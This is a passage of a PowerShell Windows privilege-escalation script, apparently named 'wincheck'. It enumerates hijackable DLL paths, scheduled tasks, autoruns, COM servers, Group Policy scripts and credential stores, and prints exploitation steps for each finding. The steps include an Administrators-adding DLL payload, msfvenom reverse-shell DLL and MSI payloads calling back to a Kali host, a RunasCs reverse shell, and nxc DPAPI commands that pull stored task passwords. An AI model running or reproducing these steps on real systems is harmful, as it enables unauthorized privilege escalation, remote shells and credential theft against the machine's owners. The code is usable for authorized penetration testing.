      $tr = $null; foreach ($t in $PhantomTested) { $b = $t.Split('|'); if ($b[0] -eq $a[0] -and [int]$b[1] -eq $script:Build -and $b[2] -eq $ed) { $tr = $b[3] } }
      $sv = Get-Service -Name $a[1] -ErrorAction SilentlyContinue; $sst = if ($sv) { "$($sv.Status)".ToLower() } else { 'state unknown' }
      $acct = "$(Reg $k 'ObjectName')"; if (-not $acct) { $acct = 'LocalSystem' }
      $sys = ($acct -match '(?i)LocalSystem')
      $rr = SvcSd $a[1]
      $fire = if ($a[4] -match '^when any user') { "fired $($a[4])" } elseif ($rr.ContainsKey('RP')) { "you can start it, no reboot: sc.exe start $($a[1])" } elseif ("$st" -eq '2') { if ($script:CanReboot) { 'starts at boot: shutdown /r /t 0 works for you (SeShutdownPrivilege)' } else { 'starts at boot and you cannot reboot (no SeShutdownPrivilege): plant it and wait for an admin or scheduled reboot' } } else { "triggered $($a[4]); you cannot start it yourself" }
      $note = if ($sys) { 'runs as SYSTEM' } else { "runs as $acct, NOT SYSTEM: payload A fails here, use payload B then PrintSpoofer/RoguePotato (needs SeImpersonate, check whoami /priv in that shell)" }
      $line = "$($a[0])  service $($a[1]) ($sst): $note. $fire"
      $rg = "$($a[2])-$(if ($a[3] -eq '0') { 'now' } else { $a[3] })"
      if ($tr -eq 'loads') { $ph += "[proven: loads on build $script:Build $ed] $line" }
      elseif ($tr) { $phx += "[tested: not loaded on build $script:Build $ed] $line" }
      elseif ($inr) { $ph2 += "[lead: build range $rg fits, not tested on build $script:Build $ed; confirm with Procmon] $line" }
      else { $phx += "[outside build range $rg, this is $script:Build] $line" }
    }
    $ph = @($ph) + @($ph2)
    if ($ph.Count) {
      Inf "  a service loads a missing DLL from the PATH. Name absent on this target (live check), ranked by proof for build $script:Build $($ed):"
      Ind $ph
      Inf "  payload A, adds you to Administrators (research-proven, SYSTEM services only): a DLL whose DllMain runs  net localgroup administrators <you> /add  . Build on Kali: x86_64-w64-mingw32-gcc -shared -o <name>.dll d.c"
      Inf "  payload B, reverse shell (any account; the only route for a LocalService or NetworkService service, then PrintSpoofer): msfvenom -p $(if ($arch -eq 'x86') { 'windows/shell_reverse_tcp' } else { 'windows/x64/shell_reverse_tcp' }) LHOST=<kali> LPORT=<port> -f dll -o <name>.dll"
      Inf "  copy <name>.dll into the writable PATH folder above, then fire the service as its line says."
    } else { Inf '  no known missing-DLL name fits this build: look for a program of your own that loads a DLL through the PATH (Procmon, a .dll ending in NAME NOT FOUND)' }
    if ($phx.Count) { Det '  names absent here but not expected to load on this build (tested no-load, or outside the build range):'; D (Ind $phx) }
    if ($present.Count) { Det '  known DLL names already in the Windows folders, so the service loads those and not yours (not hijackable here):'; D (Ind $present) }
  }
  foreach ($d in "$WIN\System32", $WIN, "$WIN\System32\spool\drivers\x64\3", "$WIN\System32\wbem", $env:ProgramFiles, ${env:ProgramFiles(x86)}, "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp") {
    if ($d -and (Test-Path -LiteralPath $d)) { $w = AclWrite $d; if ($w) { Hi 'Writable system folder' "you can write $d ($w)" } }
  }
  $w = AclWrite "$SD\"; if ($w) { Inf "you can create files in $SD\ ($w): an unquoted path that starts with $SD\Program Files is open" }
}

Sec '5. Scheduled tasks'
# the task XML is read, not the CSV list: the XML keeps the quotes of a command line and has no translated column
$SIDN = @{ 'S-1-5-18' = 'SYSTEM'; 'S-1-5-19' = 'LOCAL SERVICE'; 'S-1-5-20' = 'NETWORK SERVICE'; 'S-1-5-32-544' = 'Administrators'; 'S-1-5-32-545' = 'Users'; 'S-1-5-4' = 'INTERACTIVE'; 'S-1-5-11' = 'Authenticated Users'; 'S-1-1-0' = 'Everyone' }
$script:NT = 0; $script:WnfT = @()
# Server 2025 and Windows 11 write the account of a task as a SID. The name comes from Windows, then from WMI (local accounts),
# then from the profile list; a SID that none of them knows stays a SID
$script:SidNames = @{}
function AcctOfSid($sid) {
  if ($script:SidNames.ContainsKey($sid)) { return $script:SidNames[$sid] }
  $n = ''
  if ($Full) { try { $n = "$((New-Object Security.Principal.SecurityIdentifier($sid)).Translate([Security.Principal.NTAccount]).Value)" } catch { $n = '' } }
  if (-not $n) { $u = @(Wmi Win32_UserAccount "SID='$sid' AND LocalAccount=True"); if ($u.Count) { $n = "$($u[0].Domain)\$($u[0].Name)" } }
  if (-not $n) { $n = "$(Reg "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\$sid" 'ProfileImagePath')" -replace '^.*\\', '' }
  if (-not $n) { $n = $sid }
  $script:SidNames[$sid] = $n; $n
}
function TaskOne($name, $t) {
  $pr = @($t.Principals.Principal)[0]
  $uid = "$($pr.UserId)"; $gid = "$($pr.GroupId)"
  $who = if ($uid) { if ($uid -eq $MySid) { 'you' } elseif ($SIDN.ContainsKey($uid)) { $SIDN[$uid] } elseif ($uid -match '^S-1-5-21-') { AcctOfSid $uid } else { $uid } } else { "the group $(if ($SIDN.ContainsKey($gid)) { $SIDN[$gid] } else { $gid })" }
  # a task of a group runs as the member who is logged on: for you it runs as you
  $mine = (-not $uid) -or $uid -eq $MySid -or $uid.ToLower() -eq $MyName.ToLower() -or $uid.ToLower() -eq "$env:USERNAME".ToLower()
  $tg = @(); foreach ($n in @($t.Triggers.ChildNodes)) { if (-not $n.LocalName) { continue }; $x = $n.LocalName -replace 'Trigger$', ''; $rep = "$($n.Repetition.Interval)"; if ($rep) { $x = "$x every $($rep -replace '^PT?', '')" }; $tg += $x }
  $when = if ($tg.Count) { $tg -join ', ' } else { 'no trigger' }
  # a WNF state change starts the task, and a standard user may often update that state: a privileged task you cannot run by hand still starts.
  # Server 2025 has more than 30 such tasks of its own: they are counted here and said in one line after the task loop
  if (-not $mine -and @($t.Triggers.ChildNodes | Where-Object { $_.LocalName -eq 'WnfStateChangeTrigger' }).Count) { $script:WnfT += "$name (runs as $who)" }
  # LogonType Password: the Task Scheduler keeps the password of that account, as a credential of SYSTEM under DPAPI
  if ("$($pr.LogonType)" -eq 'Password' -and $uid -and -not $mine -and -not $SIDN.ContainsKey($uid)) {
    $script:TaskPw += $who
    Mid "task $name runs as $who with a stored password (LogonType Password): admin or SYSTEM reads that password from the credential store of SYSTEM. From Kali: nxc smb <this host> -u <admin> -p <password> --dpapi (the line with TaskScheduler:Task)"
  }
  foreach ($e in @($t.Actions.Exec)) {
    $c = "$($e.Command)".Trim(); if (-not $c) { continue }
    $script:NT++
    $act = if ($c.StartsWith('"') -or $c -notmatch ' ') { "$c $($e.Arguments)" } else { "`"$c`" $($e.Arguments)" }
    $lab = "task $name (runs as $who, $when)"
    if ($name -notlike '\Microsoft\*' -and $act -match $ARGSECRX) { Mid "task $name has what looks like a password in its arguments: $(Cut $act 170)" }
    if ($name -notlike '\Microsoft\*') { if ($mine) { Det "$lab -> $(Cut $act 150)" } else { Mid "$lab -> $(Cut $act 150)" } }
    if ($AdminFull) { continue }
    if ($uid -and -not $mine) { Pin $act $lab 1 } elseif (-not $uid) { Pin $act "$lab, for every member who logs on" 0 }
    $wd = "$($e.WorkingDirectory)"; if ($wd -and -not $mine -and (Expand $wd) -notmatch $WINRX) { $w = CanWrite (Expand $wd); if ($w) { Mid "${lab}: you can write its start folder $wd ($w)" } }
  }
  # a COM handler action loads the DLL or program of its class, in the account of the task
  foreach ($c in @($t.Actions.ComHandler)) {
    $id = "$($c.ClassId)".Trim(); if (-not $id) { continue }
    $script:NT++
    $lab = "task $name (runs as $who, $when, COM handler $id)"
    $srv = ClsidServer $id
    if ($name -notlike '\Microsoft\*') { if ($mine) { Det "$lab -> $srv" } else { Mid "$lab -> $srv" } }
    if ($AdminFull -or -not $srv) { continue }
    if ($uid -and -not $mine) { $script:TaskClsid[$id.ToLower()] = 1; Pin "`"$srv`"" $lab 1 } elseif (-not $uid) { Pin "`"$srv`"" "$lab, for every member who logs on" 0 }
  }
}
$script:TaskClsid = @{}; $script:TaskPw = @()
$tx = $null; $raw = @(schtasks.exe /query /xml ONE 2>$null)
if ($raw.Count -gt 2) { $tx = [xml]($raw -join "`n") }
if ($tx -and $tx.Tasks) {
  $nm = ''
  foreach ($n in @($tx.Tasks.ChildNodes)) { if ("$($n.NodeType)" -eq 'Comment') { $nm = "$($n.Value)".Trim() } elseif ($n.LocalName -eq 'Task') { TaskOne $nm $n } }
} else {
  Det 'schtasks gives nothing for this logon: reading the task files instead'
  foreach ($f in @(Get-ChildItem "$WIN\System32\Tasks" -Recurse -Force | Where-Object { -not $_.PSIsContainer })) {
    $x = $null; $x = [xml](Get-Content -LiteralPath $f.FullName); if ($x -and $x.Task) { TaskOne ($f.FullName.Substring("$WIN\System32\Tasks".Length)) $x.Task }
  }
}
if ($script:WnfT.Count) {
  $wnfo = @($script:WnfT | Where-Object { $_ -notlike '\Microsoft\*' })
  if ($wnfo.Count) { Mid "task $((Cap $wnfo 6) -join '; ') starts on a WNF state change and is not a task of Windows: if a user may update that state, its work runs on demand" }
  Inf "$($script:WnfT.Count) tasks of another account start on a WNF state change ($($script:WnfT.Count - $wnfo.Count) of Windows itself, names in the lists file): if a user may update that state, the work of the task (often a cleanup of a user folder) runs on demand; with a junction it can become a privileged delete"
  Det 'tasks that start on a WNF state change:'; DInd $script:WnfT
}
Det "$script:NT task actions read. A task that only an admin can read is not here: the watch at the end shows the programs it starts and the files it changes"
foreach ($f in @(Get-ChildItem "$WIN\Tasks\*.job" -Force)) { Mid "old style job file: $($f.FullName)" }

Sec '6. MSI and Windows Update'
$ie = 'SOFTWARE\Policies\Microsoft\Windows\Installer'
if ((Reg "HKLM:\$ie" 'AlwaysInstallElevated') -eq 1 -and (Reg "HKCU:\$ie" 'AlwaysInstallElevated') -eq 1) {
  Hi 'AlwaysInstallElevated' 'AlwaysInstallElevated is 1 in HKLM and HKCU: msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali> LPORT=<port> -f msi -o x.msi, then msiexec /quiet /qn /i x.msi'
}
$wu = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate'
$ws = Reg $wu 'WUServer'; if ("$ws" -match '^http://' -and (Reg "$wu\AU" 'UseWUServer') -eq 1) { Mid "Windows Update comes over plain HTTP from ${ws}: an update can be forged from the network path" }

Sec '7. Autoruns'
# every place that starts a program at boot or at the logon of any user (the HackTricks sub-page "Privilege Escalation with Autoruns").
# Only HKLM: an HKCU entry runs as yourself. Row: key | what its entries are | when they run
$run = 'Microsoft\Windows\CurrentVersion'; $tsr = 'SOFTWARE\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion'
$AR = @(
  @("HKLM:\SOFTWARE\$run\Run", 'cmd', 'at the logon of every user'),
  @("HKLM:\SOFTWARE\WOW6432Node\$run\Run", 'cmd', 'at the logon of every user'),
  @("HKLM:\SOFTWARE\$run\RunOnce", 'cmd', 'once, at the next logon of a user'),
  @("HKLM:\SOFTWARE\WOW6432Node\$run\RunOnce", 'cmd', 'once, at the next logon of a user'),
  @("HKLM:\SOFTWARE\$run\RunServices", 'cmd', 'at boot'),
  @("HKLM:\SOFTWARE\WOW6432Node\$run\RunServices", 'cmd', 'at boot'),
  @("HKLM:\SOFTWARE\$run\RunServicesOnce", 'cmd', 'once, at the next boot'),
  @("HKLM:\SOFTWARE\WOW6432Node\$run\RunServicesOnce", 'cmd', 'once, at the next boot'),
  @("HKLM:\SOFTWARE\$run\Policies\Explorer\Run", 'cmd', 'at the logon of every user'),
  @("HKLM:\$tsr\Run", 'cmd', 'at the logon of a Remote Desktop user'),
  @("HKLM:\$tsr\RunOnce", 'cmd', 'once, at the next Remote Desktop logon'),
  @("HKLM:\SOFTWARE\$run\RunOnceEx", 'oncex', 'once, at the next logon'),
  @("HKLM:\SOFTWARE\WOW6432Node\$run\RunOnceEx", 'oncex', 'once, at the next logon'),
  @('HKLM:\SOFTWARE\Microsoft\Windows\RunOnceEx', 'oncex', 'once, at the next logon'),
  @("HKLM:\$tsr\RunOnceEx", 'oncex', 'once, at the next Remote Desktop logon'),
  @('HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components', 'stub', 'at the first logon of each user'),
  @('HKLM:\SOFTWARE\WOW6432Node\Microsoft\Active Setup\Installed Components', 'stub', 'at the first logon of each user'),
  @("HKLM:\SOFTWARE\$run\Explorer\Browser Helper Objects", 'clsid', 'when a user starts Internet Explorer'),
  @("HKLM:\SOFTWARE\WOW6432Node\$run\Explorer\Browser Helper Objects", 'clsid', 'when a user starts Internet Explorer'),
  @('HKLM:\SOFTWARE\Microsoft\Internet Explorer\Extensions', 'ieext', 'when a user starts Internet Explorer'),
  @('HKLM:\SOFTWARE\WOW6432Node\Microsoft\Internet Explorer\Extensions', 'ieext', 'when a user starts Internet Explorer'),
  @('HKLM:\SOFTWARE\Classes\*\shellex\ContextMenuHandlers', 'handler', 'when a user right-clicks a file in Explorer'),
  @('HKLM:\SOFTWARE\Classes\Directory\shellex\ContextMenuHandlers', 'handler', 'when a user right-clicks a folder in Explorer'),
  @('HKLM:\SOFTWARE\Classes\Directory\Background\shellex\ContextMenuHandlers', 'handler', 'when a user right-clicks in a folder in Explorer'),
  @('HKLM:\SOFTWARE\Classes\Folder\shellex\ContextMenuHandlers', 'handler', 'when a user right-clicks a folder in Explorer'),
  @('HKLM:\SOFTWARE\Classes\Drive\shellex\ContextMenuHandlers', 'handler', 'when a user right-clicks a drive in Explorer'),
  @('HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers', 'sysdll', 'at boot'),
  @('HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Font Drivers', 'sysdll', 'at boot')
)
function Vals($k) { $p = Get-ItemProperty -LiteralPath $k; if ($p) { @($p.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' }) } }
if (-not $AdminFull) {
  foreach ($r in $AR) {
    $k = $r[0]; if (-not (Test-Path -LiteralPath $k)) { continue }
    $lab = "autorun in $($k -replace '^HKLM:\\SOFTWARE\\', '') (runs $($r[2]))"
    switch ($r[1]) {
      'cmd' { foreach ($v in Vals $k) { Pin "$($v.Value)" "$lab, entry $($v.Name)" 0; Unquoted "$($v.Value)" "$lab, entry $($v.Name)" } }
      'oncex' { foreach ($s in @(Get-ChildItem -LiteralPath $k)) { foreach ($v in Vals $s.PSPath) { Pin "$($v.Value)" "$lab, entry $($s.PSChildName)\$($v.Name)" 0 }; foreach ($d in @(Get-ChildItem -LiteralPath $s.PSPath)) { foreach ($v in Vals $d.PSPath) { Pin "$($v.Value)" "$lab, DLL $($s.PSChildName)\$($d.PSChildName)" 0 } } } }
      'stub' { foreach ($s in @(Get-ChildItem -LiteralPath $k)) { $sp = (Get-ItemProperty -LiteralPath $s.PSPath).StubPath; if ($sp -and "$sp" -notmatch '(?i)^"?(%SystemRoot%|%windir%|[a-z]:\\windows)\\') { Pin "$sp" "Active Setup $($s.PSChildName) (runs $($r[2]))" 0 } } }
      'clsid' { foreach ($s in @(Get-ChildItem -LiteralPath $k)) { $e = ClsidServer $s.PSChildName; if ($e) { Pin "`"$e`"" "$lab, class $($s.PSChildName)" 0 } } }
      'ieext' { foreach ($s in @(Get-ChildItem -LiteralPath $k)) { $p = Get-ItemProperty -LiteralPath $s.PSPath; if ($p.Exec) { Pin "$($p.Exec)" "$lab, button $($s.PSChildName)" 0 }; if ($p.ClsidExtension) { $e = ClsidServer $p.ClsidExtension; if ($e) { Pin "`"$e`"" "$lab, extension $($s.PSChildName)" 0 } } } }
      'handler' { foreach ($s in @(Get-ChildItem -LiteralPath $k)) { $id = "$((Get-ItemProperty -LiteralPath $s.PSPath).'(default)')"; if ($id -notmatch '^\{') { $id = $s.PSChildName }; $e = ClsidServer $id; if ($e) { Pin "`"$e`"" "$lab, handler $($s.PSChildName)" 0 } } }
      'sysdll' { foreach ($v in Vals $k) { $f = "$($v.Value)"; if ($f -notmatch '^[A-Za-z]:\\') { $f = "$WIN\System32\$f" }; Pin "`"$f`"" "$lab, font driver $($v.Name)" 0 } }
    }
    $w = AclWrite $k; if ($w) { Mid "you can add an entry to $k ($w): what you put there runs $($r[2]), with the account that logs on or boots it" }
  }
}
# scripts that Group Policy starts (the local policy and domain GPOs alike): a startup or shutdown script runs as SYSTEM, a logon or logoff
# script as the user it is set for. The applied list is in the registry, one key per account; the folders of the local policy are read too
$gps = @(); $gst = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Group Policy\State'
foreach ($st in @(Get-ChildItem -LiteralPath $gst -ErrorAction SilentlyContinue)) {
  $gsid = $st.PSChildName; if ($gsid -ne 'Machine' -and $gsid -notmatch '^S-1-5-21-') { continue }
  $gwho = if ($gsid -eq 'Machine') { 'SYSTEM' } elseif ($gsid -eq $MySid) { 'you' } else { $gpn = "$(Reg "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\$gsid" 'ProfileImagePath')" -replace '^.*\\', ''; if ($gpn) { "the user $gpn" } else { "the user $gsid" } }
  foreach ($ty in 'Startup', 'Shutdown', 'Logon', 'Logoff') {
    foreach ($gk in @(Get-ChildItem -LiteralPath "$($st.PSPath)\Scripts\$ty" -ErrorAction SilentlyContinue)) {
      $gfs = "$((Get-ItemProperty -LiteralPath $gk.PSPath).FileSysPath)"
      foreach ($sx in @(Get-ChildItem -LiteralPath $gk.PSPath -ErrorAction SilentlyContinue)) {
        $p = Get-ItemProperty -LiteralPath $sx.PSPath; if (-not $p.Script) { continue }
        $gsc = "$($p.Script)"; if ($gsc -notmatch '^([A-Za-z]:\\|\\\\)' -and $gfs) { $gsc = "$gfs\Scripts\$ty\$gsc" }
        $gps += , @($gsc, "$($p.Parameters)", $ty, $gwho)
      }
    }
  }
}
foreach ($d in @(@('Machine', 'Startup'), @('Machine', 'Shutdown'), @('User', 'Logon'), @('User', 'Logoff'))) {
  foreach ($f in @(Get-ChildItem -LiteralPath "$WIN\System32\GroupPolicy\$($d[0])\Scripts\$($d[1])" -Force -ErrorAction SilentlyContinue | Where-Object { -not $_.PSIsContainer })) { $gps += , @($f.FullName, '', $d[1], $(if ($d[0] -eq 'Machine') { 'SYSTEM' } else { 'every user who logs on' })) }
}
$gseen = @{}
foreach ($x in $gps) {
  $k = "$($x[2])|$($x[0])".ToLower(); if ($gseen.ContainsKey($k)) { continue }; $gseen[$k] = 1
  $lab = "Group Policy $($x[2].ToLower()) script (runs as $($x[3]))"
  if ($x[3] -eq 'you') { Det "${lab}: $($x[0]) $($x[1])" } else { Mid "${lab}: $($x[0]) $($x[1])" }
  if ("$($x[1])" -match $ARGSECRX) { Mid "$lab has what looks like a password in its parameters: $(Cut $x[1] 160)" }
  if (-not $AdminFull -and $x[3] -ne 'you') { Pin "`"$($x[0])`"" $lab 1 }
  if ($x[0] -match '(?i)\.(bat|cmd|ps1|vbs|js|kix|txt)$' -and (Test-Path -LiteralPath $x[0])) {
    $ls = @(Sel $x[0] '(?i)pass|pwd|/user:|cred|net\s+use' | Select-Object -First 4)
    if ($ls.Count) { Ind ($ls | ForEach-Object { "$($x[0]):$($_.LineNumber): $(Cut $_.Line.Trim() 170)" }) }
  }
}
$wl = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
$ui = "$(Reg $wl 'Userinit')"; if ($ui -and $ui -notmatch '(?i)^([a-z]:\\windows\\system32\\)?userinit\.exe,?\s*$') { Mid "Winlogon Userinit is not the default: $ui"; Pin $ui 'Winlogon Userinit' 0 }
$sh = "$(Reg $wl 'Shell')"; if ($sh -and $sh -notmatch '(?i)^explorer\.exe$') { Mid "Winlogon Shell is not the default: $sh"; Pin $sh 'Winlogon Shell' 0 }
if (-not $AdminFull) { $w = AclWrite $wl; if ($w) { Hi 'Winlogon Userinit or Shell' "you can write the Winlogon key ($w): a Userinit or Shell value runs your program at the logon of every user, admins too" } }
$ai = "$(Reg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows' 'AppInit_DLLs')"; if ($ai.Trim()) { Mid "AppInit_DLLs: $ai"; Pin $ai 'AppInit_DLLs' 0 }
# permanent WMI event subscriptions: a consumer runs a command line or a script as SYSTEM each time its filter fires.
# Windows ships one consumer that only writes to the event log. An account that may not read the namespace gets nothing here
foreach ($wc in @(Get-WmiObject -Namespace root\subscription -Class __EventConsumer -ErrorAction SilentlyContinue)) {
  $wn = "$($wc.__CLASS)"; if ($wn -eq 'NTEventLogEventConsumer') { continue }
  $wcmd = if ($wn -eq 'CommandLineEventConsumer') { if ($wc.CommandLineTemplate) { "$($wc.CommandLineTemplate)" } else { "$($wc.ExecutablePath)" } } elseif ($wn -eq 'ActiveScriptEventConsumer') { "$($wc.ScriptFileName)" } else { '' }
  if ($wcmd) { Mid "WMI event consumer $($wc.Name) ($wn) runs as SYSTEM when its filter fires: $(Cut $wcmd 200)"; Pin $wcmd "WMI event consumer $($wc.Name)" $true }
  elseif ($wn -eq 'ActiveScriptEventConsumer') { Mid "WMI event consumer $($wc.Name) runs a script kept in WMI as SYSTEM when its filter fires: $(Cut ("$($wc.ScriptText)" -replace '\s+', ' ') 200)" }
}
foreach ($i in @(Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options')) {
  $d = (Get-ItemProperty -LiteralPath $i.PSPath).Debugger; if ($d) { Mid "Image File Execution Options: $($i.PSChildName) starts the debugger $d" }
}
if (-not $AdminFull) { $w = AclWrite 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options'; if ($w) { Hi 'Image File Execution Options' "you can write the Image File Execution Options key ($w): a Debugger value for a program that SYSTEM or an admin starts runs your command in its place" } }
$as = "$(Reg 'HKLM:\SYSTEM\CurrentControlSet\Control\SafeBoot' 'AlternateShell')"; if ($as -and $as -notmatch '(?i)^cmd\.exe$') { Mid "Safe Mode AlternateShell is not cmd.exe: $as" }
# the open command of a program type: "%1" %* by default. Another value runs whenever any user opens that type
foreach ($t in 'exefile', 'batfile', 'cmdfile', 'comfile') {
  $k = "HKLM:\SOFTWARE\Classes\$t\shell\open\command"; $v = "$((Get-ItemProperty -LiteralPath $k).'(default)')"
  if ($v -and $v -notmatch '^\s*"%1"\s*%\*\s*$') { Mid "the open command of $t is not the default: $v" }
  if (-not $AdminFull) { $w = AclWrite $k; if ($w) { Hi 'File type open command' "you can write the open command of $t ($w): every program of that type that anyone starts from Explorer runs your command first" } }
}
# the startup folder of all users, also where the Shell Folders keys move it
$su = "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"
$sus = @($su)
foreach ($k in "HKLM:\SOFTWARE\$run\Explorer\Shell Folders", "HKLM:\SOFTWARE\$run\Explorer\User Shell Folders") {
  $v = Expand "$(Reg $k 'Common Startup')"; if ($v -and $v.TrimEnd('\') -ne $su) { Mid "the startup folder of all users is moved to $v ($k)"; $sus += $v.TrimEnd('\') }
  if (-not $AdminFull) { $w = AclWrite $k; if ($w) { Hi 'Common Startup folder' "you can write $k ($w): point Common Startup at a folder of yours, its programs run at the logon of every user" } }
}
foreach ($d in @($sus | Select-Object -Unique)) {
  if ($d -ne $su -and -not $AdminFull) { $w = AclWrite $d; if ($w) { Hi 'Common Startup folder' "you can write the startup folder of all users $d ($w): a program there runs at the logon of every user" } }
  foreach ($f in @(Get-ChildItem -LiteralPath $d -Force | Where-Object { $_.Name -ne 'desktop.ini' })) { $w = $null; if (-not $AdminFull) { $w = AclWrite $f.FullName }; if ($w) { Mid "Startup folder of all users: you can change $($f.FullName) ($w), it runs at the logon of every user" } else { Det "Startup folder of all users: $($f.FullName)" } }
}
# every COM class of HKLM whose DLL or program sits outside the Windows folder. A file you can change, or a missing file in a folder
# where you can create it, runs inside whatever loads that class: a service or a task of another account gives its account
if (-not $AdminFull) {
  # most classes point into the Windows folder or name a bare DLL (found in System32): one plain regex drops them before the slower path work
  $COMWIN = '(?i)^"?(%systemroot%|%windir%|[a-z]:\\windows\\|\\\\\?\\|system32\\|[^\\%]+$)'
  $sw = Get-Date; $cw = @{}; $cord = @(); $ncl = 0; $cut = $false
  foreach ($cr in 'SOFTWARE\Classes\CLSID', 'SOFTWARE\WOW6432Node\Classes\CLSID') {
    # ConstrainedLanguage: the provider needs minutes for these keys. reg.exe prints every class with its default value in one call
    # (a key line, then the value line); the same filter runs on that list. Without it (no result folder, or reg.exe closed by policy)
    # the provider reads the keys, up to the 25 second limit
    $ck = $null
    if (-not $Full) {
      $rq = RunCapped "$WIN\System32\reg.exe" "query `"HKLM\$cr`" /s /ve" 45
      if ($rq -ne $null -and @($rq).Count -gt 10) {
        $id = ''
        foreach ($l in $rq) {
          if ($l -match '^HKEY_LOCAL_MACHINE\\.*\\(\{[^\\]+\})\\(InprocServer32|LocalServer32)$') { $id = $matches[1]; continue }
          if ($l -match '^HKEY_') { $id = ''; continue }
          if (-not $id -or $l -notmatch '^\s+\S.*?\s+REG_(EXPAND_)?SZ\s+(.+)$') { continue }
          $v = $matches[2].Trim(); $ncl++
          if ($v -match $COMWIN -or $v -match '^\(.*\)$') { continue }
          $p = ExeOf $v; if (-not $p -or $p -notmatch '^[A-Za-z]:\\' -or $p -match $WINRX) { continue }
          $w = CanWrite $p; if (-not $w) { continue }
          $pk = $p.ToLower(); if (-not $cw.ContainsKey($pk)) { $cw[$pk] = @($p, $w, @()); $cord += $pk }
          $cw[$pk][2] += $id
        }
        continue
      }
    }
    if ($Full) { $ck = [Microsoft.Win32.Registry]::LocalMachine.OpenSubKey($cr); if (-not $ck) { continue }; $cids = $ck.GetSubKeyNames() }
    else { $cids = @(Get-ChildItem -LiteralPath "HKLM:\$cr" -ErrorAction SilentlyContinue | ForEach-Object { $_.PSChildName }) }
    $ci = 0
    foreach ($id in $cids) {
      $ci++; if ($ci % 200 -eq 0 -and ((Get-Date) - $sw).TotalSeconds -gt 25) { $cut = $true; break }
      foreach ($sv in 'InprocServer32', 'LocalServer32') {
        if ($Full) { $s = $ck.OpenSubKey("$id\$sv"); if (-not $s) { continue }; $v = "$($s.GetValue(''))"; $s.Close() }
        else { $v = "$((Get-ItemProperty -LiteralPath "HKLM:\$cr\$id\$sv" -ErrorAction SilentlyContinue).'(default)')" }
        if (-not $v) { continue }
        $ncl++
        if ($v -match $COMWIN) { continue }
        $p = ExeOf $v; if (-not $p -or $p -notmatch '^[A-Za-z]:\\' -or $p -match $WINRX) { continue }
        $w = CanWrite $p; if (-not $w) { continue }
        $pk = $p.ToLower(); if (-not $cw.ContainsKey($pk)) { $cw[$pk] = @($p, $w, @()); $cord += $pk }
        $cw[$pk][2] += $id
      }
    }
    if ($ck) { $ck.Close() }; if ($cut) { break }
  }
  $nc = 0
  foreach ($pk in $cord) {
    $x = $cw[$pk]; $ids = @($x[2]); $tk = @($ids | Where-Object { $script:TaskClsid.ContainsKey($_.ToLower()) })
    if ($tk.Count) { continue }
    $nc++; $t = "COM server $($x[0]) ($($x[1])), class $($ids[0])$(if ($ids.Count -gt 1) { " and $($ids.Count - 1) more" }): whatever loads that class runs your code in its account; find the loader with the watch below or Procmon"
    if ($nc -le 8) { Mid $t } else { Det "[+] $t" }
  }
  if ($nc -gt 8) { Inf "$($nc - 8) more COM servers you can change or create: in the lists file" }
  Det "$ncl COM server entries read"
  if ($cut) { NotRead 'every COM class (the 25 second limit was reached)' 'reg query HKLM\SOFTWARE\Classes\CLSID /s /f InprocServer32 /k lists the rest' }
}
Sec '8. Credentials in known places'
$U = "$SD\Users\*"
$SECRX = '(?i)pass|pwd|secret|token|cred|securestring|net\s+use|runas|cmdkey|sshpass|plink|psexec|sqlcmd|mysql|/user:|-u\s+\S+\s+-p|apikey|api_key'
function Readable($f) { $e = $null; Get-Content -LiteralPath $f -TotalCount 1 -ErrorVariable e -ErrorAction SilentlyContinue | Out-Null; -not $e }
function Files($patterns) { @(Get-ChildItem -Path $patterns -Force -ErrorAction SilentlyContinue | Where-Object { -not $_.PSIsContainer }) }
# the profile a file sits in, read from the path below the walked root
$RootL = $Root.ToLower()
function Rel($f) { if ("$f".ToLower().StartsWith($RootL)) { "$f".Substring($Root.Length) } else { "$f" } }
function Owner($f) { if ((Rel $f) -match '(?i)^(?:[a-z]:\\)?(?:Windows\.old\\)?Users\\([^\\]+)\\') { $matches[1] } else { '' } }
# the first $n lines on the screen, the rest in the lists file
function IndCap($lines, $n) { $a = @($lines); if ($a.Count -le $n) { Ind $a } else { Ind $a[0..($n - 1)]; DInd $a[$n..($a.Count - 1)]; Inf "$($a.Count - $n) more: in the lists file" } }
# why a value under DPAPI did not open in this shell, and the one way that opens it
function DpWhy($own) {
  if ($own -and $own -ne $env:USERNAME) { "it opens for $own only. As ${own}: run wincheck. From Kali as an admin of this host: nxc smb <this host> -u <admin> -p <password> --dpapi (it opens a profile whose password it knows; a domain admin opens every profile)" }
  elseif ($script:NetLogon) { 'this logon has no DPAPI key (a network logon such as WinRM). RunasCs.exe <user> <pass> cmd.exe -r <kali>:<port> -l 2 gives a shell with an interactive logon (or RDP in): run wincheck there' }
  else { 'DPAPI of this account did not open it (saved by another account, or on another host)' }
}
function DpNeed($what, $own) { if ($own -and $own -ne $env:USERNAME) { Need $what "as ${own}: wincheck; or from Kali: nxc smb <this host> -u <admin> -p <password> --dpapi" } elseif ($script:NetLogon) { Need $what 'wincheck again from an interactive logon of this account (RDP, or a RunasCs.exe -l 2 shell)' } else { Need $what 'wincheck as the account that saved it; or from Kali: nxc smb <this host> -u <admin> -p <password> --dpapi' } }
# a file whose saved passwords this run can open. Prints the opened values, or the one line that says why a value stayed closed.
# Prints nothing when the file holds no saved password (the caller then names the file as before). A file is read once
# (the table keeps 1 for a file that was read and 2 for a file whose secrets were printed: section 9 does not name that one again)
$script:Looted = @{}
